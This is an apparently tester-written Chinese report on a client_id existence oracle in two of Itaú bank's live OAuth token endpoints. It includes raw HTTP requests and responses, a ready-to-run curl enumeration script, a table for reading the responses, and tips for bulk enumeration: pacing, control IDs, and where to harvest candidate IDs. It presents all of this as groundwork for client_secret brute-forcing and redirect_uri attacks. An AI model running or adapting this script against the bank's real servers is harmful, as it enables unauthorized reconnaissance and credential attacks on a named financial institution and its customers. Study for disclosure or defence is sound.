# Itaú OAuth 授权服务器 client_id 注册状态 oracle

## 结论
两个 OAuth 端点对「client_id 已注册 / 未注册」返回稳定的不同错误码与不同响应长度，
因此在**零凭据**下即可对 Itaú 的 OAuth 客户端注册表做无限次匿名枚举，用于后续
client_secret 爆破、redirect_uri 组合、以及发现官网未公开的内部/第三方 client。
不涉及客户数据，属低危信息泄露。

## 端点 A：openid.itau.com.br（自研 Cnnnn 错误码，强制客户端证书）

### 已注册 client（阳性）
```
POST /api/oauth/token HTTP/1.1
Host: openid.itau.com.br
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials&client_id=f3c7c3bc-b4bb-48a4-8dad-07e0489cce70
```
```
HTTP/1.1 403 (129B)
{"messages":[{"codigo":"C100","mensagem":"Ausência do certificado na chamada"}]}
```
含义：已通过「应用信息查询」，进入「客户端证书校验」分支（无证书 → C100）。
说明该校验分支前仍要求 mTLS，本 oracle 拿不到令牌。

### 未注册 client（阴性）
```
POST /api/oauth/token HTTP/1.1
Host: openid.itau.com.br
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials&client_id=11111111-1111-4111-8111-111111111111
```
```
HTTP/1.1 401 (78B)
{"message":"Falha ao obter informações da aplicação filter failed"}
```
含义：在「应用信息查询」阶段即失败，未进入证书分支。

### 交叉验证
对同一已注册 client 换 grant：
- grant_type=client_credentials → 403 C100
- grant_type=password → 403 C100
- grant_type=authorization_code → 403 C100

两态由 **client 注册状态** 决定，与 grant_type 无关。

## 端点 B：loginh.itau.com.br（IBM Security Verify Access / ISAM 10.0.x，SPS OAuth）

路径族：`/oauth/sps/oauth/oauth20/{token,introspect,device_authorize}`

### 缺参数（基线，证明端点活着）
```
POST /oauth/sps/oauth/oauth20/token HTTP/1.1
Host: loginh.itau.com.br
Content-Type: application/x-www-form-urlencoded

(空 body)
```
```
HTTP/1.1 400 (126B)
{"error_description":"FBTOAU202E The required parameter: [client_id] was not found in the request.","error":"invalid_request"}
```

### 携带未注册 client_id
```
POST /oauth/sps/oauth/oauth20/token HTTP/1.1
Host: loginh.itau.com.br
Content-Type: application/x-www-form-urlencoded

client_id=f3c7c3bc-b4bb-48a4-8dad-07e0489cce70&grant_type=client_credentials
```
```
HTTP/1.1 400 (101B)
{"error_description":"FBTOAU203E The client identifier could not be found.","error":"invalid_client"}
```
注意语义：在**该实例**上 FBTOAU203E 表示「该 client_id 在本方注册表里查不到」，
而 FBTOAU202E 只表示「请求里没带 client_id」。两者构成第二组存在性 oracle。
`introspect` 与 `device_authorize` 复现同一 202E/203E 分叉。

## 两套注册表不同步
同一 client_id 可能在一侧存在、另一侧不存在（例：某 AAD app id 在 openid 侧回
401 filter failed，在 loginh 侧回 203E），说明两侧各维护一份客户端注册表。
判定要以「你要攻击的那个端点」自身结论为准，不要跨端套用。

## 一步复现脚本
```bash
#!/usr/bin/env bash
# 用法: ./itau_oauth_client_oracle.sh <client_id> [proxy|'']
CID="$1"; P="${2:-}"
CURL="curl -sk --noproxy '*' -m 15"
[ -n "$P" ] && CURL="$CURL -x $P"

echo "== openid.itau.com.br =="
$CURL -o /tmp/o1 -w '%{http_code} %{size_download}B ' -X POST \
  'https://openid.itau.com.br/api/oauth/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "grant_type=client_credentials" --data-urlencode "client_id=$CID"
cat /tmp/o1; echo

echo "== loginh.itau.com.br (ISAM) =="
$CURL -o /tmp/o2 -w '%{http_code} %{size_download}B ' -X POST \
  'https://loginh.itau.com.br/oauth/sps/oauth/oauth20/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "client_id=$CID" --data-urlencode "grant_type=client_credentials"
cat /tmp/o2; echo
```

判定表：

| 端点 | 回显 | 结论 |
|---|---|---|
| openid `/api/oauth/token` | 403 + `C100` + 129B | client 已注册 |
| openid `/api/oauth/token` | 401 + `filter failed` + 78B | client 未注册 |
| loginh `/oauth20/token` | 400 + `FBTOAU203E` + 101B | 本方未注册 |
| loginh `/oauth20/token` | 400 + `FBTOAU202E` + 126B | 未带 client_id（不是结论，回归基线） |

## 批量枚举注意事项
- 一个随机 UUID 作阴性对照、一个已注册 ID 作阳性对照，每批开头各跑一次；
  若两者开始返回同一错误码，端点已改版或 WAF 统一拦截，oracle 失效，停。
- 串行、间隔 ≥1s；两态差异只在响应体与字节数，用 `%{http_code} %{size_download}` 判最快。
- client_id 候选来源：SPA bundle（`client_id|clientId|ClientId`）、移动 App 资源、
  `.well-known/openid-configuration`、第三方集成/开发者文档、公开 SDK 默认值。

## 失败模式
- 全 HTML / 200 / 奇怪字节数 → 本机系统代理劫持，必须 `--noproxy '*'`。
- 203E 一直不出现 → client_id 被塞进了 query 或编码坏，改 form body 并 urlencode。
- 误以为拿到令牌 → C100 之后仍要求 mTLS 客户端证书，本 oracle 只做存在性筛选。